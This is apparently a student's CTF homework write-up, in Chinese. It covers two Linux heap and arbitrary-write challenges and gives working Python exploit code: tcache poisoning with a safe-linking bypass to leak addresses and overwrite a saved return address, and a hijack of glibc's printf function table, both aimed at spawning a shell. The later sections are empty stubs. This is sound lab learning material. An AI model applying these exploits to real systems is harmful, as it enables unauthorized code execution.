學號：415551013
姓名：呂安曦

# 1. slime machine revenge revenge
## 題目

**slime machine revenge revenge**

Cute slime
並附了 nc 連線和原始檔案 `dist/share/slime_machine.c`
## 分析
![[HW3-3_checksec.png|441]]
-> 有開 PIE -> 程式每次執行會隨機挑一個基底位址載入（ASLR）
##### 程式碼
系統有五個主要功能：`create`、`delete`、`get information`、`set information`、`gift`
1. **create**：創建一隻史萊姆，並 `malloc` 一個空間給他
   ```c
   void create() {
	    if (idx >= 0x100)  return; 
	    int size; 
	    printf("size: "); scanf("%d", &size);
	    
	    if(size > 0x90) puts("Too large");
	    else{
	        slime_size[idx] = size;
	        slime_ptrs[idx] = malloc(size);
	        slime_status[idx] = 1;
	        
	        printf("Create!!! SLIME[%d]\n", idx);
	        idx++;
	    }
	}
   ```
   - 史萊姆數量上限為 100 隻
   - 每個史萊姆大小 $\leq$ 0x90
1. **delete**：正常的刪除史萊姆並 `free` 掉分配給他的空間
2. **get information**：獲得指定 idx 的史萊姆資訊
   ```c
   void get(){
	    int idx;
	    printf("index: "); scanf("%d", &idx);
	    if(idx < 0 || idx > 0x100){
	        printf("error index\n");
	        return;
	    }
	    printf("SLIME[%d]: %s\n", idx, slime_ptrs[idx]);
	}
   ```
   沒有檢查史萊姆是否存在 --> 可以讀取已經刪除的史萊姆資訊
3. **set information**：修改指定 idx 的史萊姆資訊為任意內容
   ```c
   void set() {
	    int idx;
	    printf("index: "); scanf("%d", &idx);
	    if(idx < 0 || idx > 0x100){
	        printf("error index\n");
	        return;
	    }
	    printf("data: ");
	    read(0, slime_ptrs[idx], slime_size[idx]); 
	}
   ```
   沒有檢查史萊姆是否存在 --> 可以修改已經刪除的史萊姆資訊
      >[!abstract] read()
   >`read(int fd, void *buf, size_t count)`
   >- `read(0, ptr, size)`：從標準輸入（stdin，`fd` 0）最多讀取 `size` 個位元組，直接寫入 `ptr` 指向的記憶體位址
4. **gift**
   ```c
   int LD_GIFT(struct dl_phdr_info *info, size_t size, void *data) {
	    if (strstr(info->dlpi_name, "/lib64/ld-linux-x86-64.so.2") != NULL) 
	        printf("gift: %p\n", (void *)info->dlpi_addr);
	    return 0;
	}
	
	if (dl_iterate_phdr(LD_GIFT, NULL) == -1) {
		perror("dl_iterate_phdr failed");
		return EXIT_FAILURE;
	}
   ```
   `dl_iterate_phdr()`：遍歷程式載入的 ELF 物件（例如執行檔、共享函式庫），並呼叫 `LD_GIFT()`，由 `LD_GIFT()` 印出 Linux 動態連結器（ld-linux）的 base address

## 解題
##### 流程
1. **獲得 ld base**：從 `LD_GIFT()` 獲得 ld  base address
2. **洩漏 PIE**：
	1. `ld_base + LD_R_DEBUG` 算出 `_r_debug` 位址，對 `+0x8`（`r_map` 欄位） tcache poisoning，拿到 `r_map` 指標
	   >[!abstract] `_r_debug`
	   >ld.so（動態連結器）內部維護的除錯用結構，包含目前載入的共享函式庫及所在位址資訊
	   >```c
	   >struct r_debug {	    
	   >	int r_version;              // +0x0	    
	   >	struct link_map *r_map;     // +0x8  
	   >	...
	};
	   >```
	   >`link_map` 是一條鏈結串列，每個節點代表一個被載入的模組，例如：
	   >```text
	   >r_map ──► [link_map: chal] ──► [link_map: libc]  ─ ... ─► NULL
	   > 		   l_addr = ?           l_addr = ?
	   > 		   l_name = "..."       l_name = "..."            
	   > 		   l_next ──┘           l_next = NULL
	   >```
	   >通常第一個節點是主執行檔
	   
	2. 主執行檔載入完後，ld.so 會把「PIE 實際載入的位址」記錄在主執行檔的  `l_addr` 
	   -> 對 `r_map` tcache poisoning，讀出 `link_map` 開頭（`l_addr` 欄位）
1. **【沒有用到】洩漏 libc**：
   從 ld.so 的 `_rtld_global` 結構找 libc 的 `link_map`，poisoning 讀出它的 `l_addr`，拿到 libc base。
   
2. **洩漏 stack**：
	1. 對 `slime_ptrs` 陣列 (`pie + SLIME_PTRS`)  poisoning，把 `slime_ptrs[0]` 覆蓋為「ld.so 內部的 `__libc_stack_end`」位址
	   >`__libc_stack_end`：用來記錄程式啟動時主執行緒 stack 頂端邊界
	   
	2. 用 `get(0)` 印出 stack 頂端的位址
3. **組 return address**：
   - 用`pie + WIN` 算出 `win()` 函式的實際位址，並從執行檔檢查 binary 的結果得出 `WIN_RET` = `WIN` + 0x19 
   - 用 `stack_end` + `MAIN_SAVED_RIP` 算出 `main()` 的 return address 並 poisoning，
   - 對齊填充、`WIN_RET` 和 `win` 位址，讓程式返回時跳進 `win()`
1. 結束 `main()`，跳進 `win()` 執行 `system("/bin/sh")`，拿到 shell 


##### 實作
1. offset 和位址用 Docker 內跑 `get_addr.py` 得出
   ```python
   LD_RTLD_GLOBAL = 0x3a040 
	LD_R_DEBUG = 0x3b118
	LD_STACK_END = 0x39a90
	LIBC_SYSTEM = 0x50d00
	LIBC_ENVIRON = 0x222200
	WIN = 0x1681
	PIE_DYNAMIC = 0x3d68
	SLIME_PTRS = 0x4040
	MAIN_SAVED_RIP = -0x108
	STACK_END_ENVIRON = -0x18
   ```
2. `poison_to()`：Tcache poisoning
   下一次大小為 size 的配置落在 target 位址，並回傳該配置的 slime index
   ```python
   def poison_to(target, size):
	    global heapbase, heap_offset
	    d_chunk = max(size + 0x10, 0x20)  # 相鄰 chunk 的距離 (0x10: header)
	
	    # tcache: B → A
	    a = create(size)
	    b = create(size)
	    delete(a)
	    delete(b)
	
	    fd_a = u64(get(a)[:8].ljust(8, b"\0"))      # 補 \0 補到 8 bytes
	    fd_b_data = get(b)
	    fd_b = u64(fd_b_data[:8].ljust(8, b"\0"))
	    if heapbase is None:
	        heapbase = fd_a << 12                           # safe-linking
	        mask = (1 << (8 * min(len(fd_b_data), 8))) - 1  # 取前面的部分
	        
	        # 測試 A 在這個 heap page 的位移
	        for move in range(0, 0x1000, 0x10):
	            candidate = heapbase + move
	            if ((candidate ^ ((candidate + d_chunk) >> 12)) & mask) \
		            == (fd_b & mask):
	                heap_offset = move
	                break
	        else:
	            raise RuntimeError("cannot initialize heap offset")
	
	    chunk_a = heapbase + heap_offset
	    chunk_b = chunk_a + d_chunk
	    heap_offset += 2 * d_chunk  # chunk_a + chunk_b
	
	    # 偽造的 fd 值，依「存放位置」重新 safe-linking 
	    dec_target = (target & ~0xf) ^ (chunk_b >> 12)
	    set_info(b, p64(dec_target), size)
	    create(size)                            # 取 b 
	    return create(size)                     # dec_target 位址對應的 chunk
   ```
   - `mask`：只比較低 32 bits、忽略補出的高位零，避免排除正確的 safe-linking 位址候選
     舉例：
     ```
	記憶體：      [A] [B] [C] [D] [\0] [X] [Y] [Z]
	get() 回傳：  [A] [B] [C] [D]
	補成 8 bytes：[A] [B] [C] [D] [0] [0] [0] [0]
	.-----------.------------------------------------------------
	目的為比較：   [A] [B] [C] [D] [忽略] [忽略] [忽略] [忽略]
     ```
1. 獲得 ld base
   ```python
	r.sendlineafter(b'>>> ',b'5')
	r.recvuntil(b"gift: ")
	ld_base = int(r.recvline(),16)
	print("ld: ", ld_base)
   ```
2. 洩漏 PIE
   ```python
   # ========= Leak loader and PIE =========
	r_debug = ld_base + LD_R_DEBUG #  _r_debug
	r_map = u64(get(poison_to(r_debug + 8, 0x30))[:8].ljust(8, b"\0"))
	
	dec_idx = poison_to(r_map, 8)
	for byte in range(1, 4):
	    set_info(dec_idx, b"\x01" * byte, byte)
	    data = get(dec_idx)
	    if len(data) >= 6:
	        pie = u64(data[:8].ljust(8, b"\0")) & ~((1 << (8 * byte)) - 1)
	        set_info(dec_idx, b"\0" * byte, byte)  # 恢復 r_map 原本的 PIE 位址
	        break
	else:
	    raise RuntimeError("PIE leak was truncated")
	print("PIE: ", pie)
   ```
3. 洩漏 stack
   ```python
   # ========= Leak stack and overwrite saved RIP =========
	dec_idx = poison_to(pie + SLIME_PTRS, 0x30)
	set_info(dec_idx, p64(ld_base + LD_STACK_END), 0x30)
	stack_end = u64(get(0)[:8].ljust(8, b"\0"))
	print("stack_end: ", stack_end)
   ```
4. 組 return address
   ```python
   win = pie + WIN
	WIN_RET = WIN + 0x19    # 執行檔檢查 binary 的結果
	retaddr = stack_end + MAIN_SAVED_RIP
	dec_idx = poison_to(retaddr, 0x30)
	set_info(dec_idx, b"A" * (retaddr & 0xf) + p64(pie + WIN_RET) + p64(win), 0x30)
	print("ret target: ", retaddr)
	
	r.sendlineafter(b'>>> ', b'6')
	r.interactive()
   ```
1. 取得 flag
   ![[HW3-3_flag.png]]
   flag = `CTF{slime_not_a_bad_slime@when_dont_need_to_do_heap_exploit:(}`


# 2. 特別的愛給特別的你
## 題目

**特別的愛給特別的你**

special love for special you
並附了 nc 連線和原始檔案 `dist/share/chal.c`
## 分析
checksec
![[HW3-4_checksec.png|359]]
Full RELRO → GOT 唯讀，不能覆寫 GOT

##### 程式碼
```c
void win(){
    system("/bin/sh");
}

__attribute__((constructor)) void init_program(){
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stdin, NULL, _IONBF, 0);
    int lol = 67;
    puts("Special gifts for a special you:");
    printf("init_program: %p\n", init_program);
    printf("puts: %p\n", puts);
    printf("lol: %p\n", &lol);
}

int main(){
    puts("An special arbitrary write for a special you!!!");
    uint64_t *target = 0;
    uint64_t value = 0;
    scanf("%p %zx", &target, &value);
    *target = value;
    printf("write %lx -> %p\n", value, target);
    _exit(0);
}
```
- `init_program` 洩漏
	- init_program 自己的位址 -> 可以推出 PIE base
	- puts 的位址 -> 可以推出 libc base
	- 區域變數 lol 的位址 -> 可以推出 stack 位址、main() 在 stack 上的固定偏移

- `main()`
  讀進一個位址（target）跟一個數值（value），並 `*target = value`
  --> 任意寫入


## 解題
##### 流程
1. 查找 offset 的值
2. 第一次任意寫入：改 printf 的函式表，讓 `%x` 指向 stack 上存有 `main` 位址的位置
   >`printf` 處理 `%lx` 時，glibc 會查 `x` 並呼叫裡面的指標
   >-> 讀出的指標是 main -> 再次進入 main
   
   選在 `printf_function_table` / `printf_arginfo_table` 這兩個相鄰的 libc 全域變數交界，錯開 7 bytes，讓一次 8-byte 寫入從 `P+7` 開始，同時讓目標指標對齊在 `P+8`
3. 第二次任意寫入：把 `win()` 的位址寫進二進位一塊可控、可讀寫的記憶體
4. 第三次任意寫入：讓 `%x` 指向剛剛的記憶體（讓 `%x` 改為呼叫 `win`）
   `printf` 處理 `%lx` 時，glibc 查出 `win()`
5. 獲得 bin/sh

##### 實作
1. 在本地查找 offset 的值
	```bash
	readelf -sW chal | grep -E ' (init_program|win|main)$'
	readelf -sW /lib/x86_64-linux-gnu/libc.so.6 | grep ' puts@@
	```
	![[HW3-4_offsets.png]]
	- init = 0x1213
	- win = 0x11f9
	- puts = 0x8db60
	
	![[HW3-4_writable.png]]
	- writable = 0x4000
	
	![[HW3-4_printf_table.png|323]]
	- printf_table = 0x212700
	
	![[HW3-4_leak_stack.png|243]]![[HW3-4_ret_slot.png|650]]
	- ret_offset = 0x6c

2. 第一次任意寫入
   ```python
   printf_func_table = libcbase + p_table_offset

	r.sendlineafter(
	    b"An special arbitrary write for a special you!!!\n", 
	    # 讓一次 8-byte 寫同時達成「把 1 寫到 printf_func_table+7」
	    hex(printf_func_table + 0x7).encode() + b" " 
	    + hex((1 | ((main_addr - (ord('x') * 8))) << 8)).encode()
	)
   ```

3. 第二次任意寫入
   ```python
   writable = piebase + writable_offset
	win_addr = piebase + win_offset
	
	r.sendlineafter(
	    b"An special arbitrary write for a special you!!!\n", 
	    hex(writable).encode() + b" " + hex(win_addr).encode()
	)
   ```
4. 第三次任意寫入
   ```python
   r.sendlineafter(
	    b"An special arbitrary write for a special you!!!\n", 
	    hex(printf_func_table + 0x7).encode() 
	    + b" " + hex((1 | ((writable - (ord('x') * 8))) << 8)).encode()
	)
   ```
5. 獲得 flag
	![[HW3-4_flag.png|492]]
	flag = `CTF{This_Is_a_SpeCia1_LLOVE_FOR_y0U@Do_Y0u_L1k3_mY_lOv3???}`

# 3. SimpleNote SP0



# 4. 獨屬於你的魔法


# 5. 魔法少女まどか☆マギカ



---
## 題目

**...**

...
並附了 nc 連線和原始檔案 `dist/share/chal.c`
## 分析
## 解題
##### 流程
##### 實作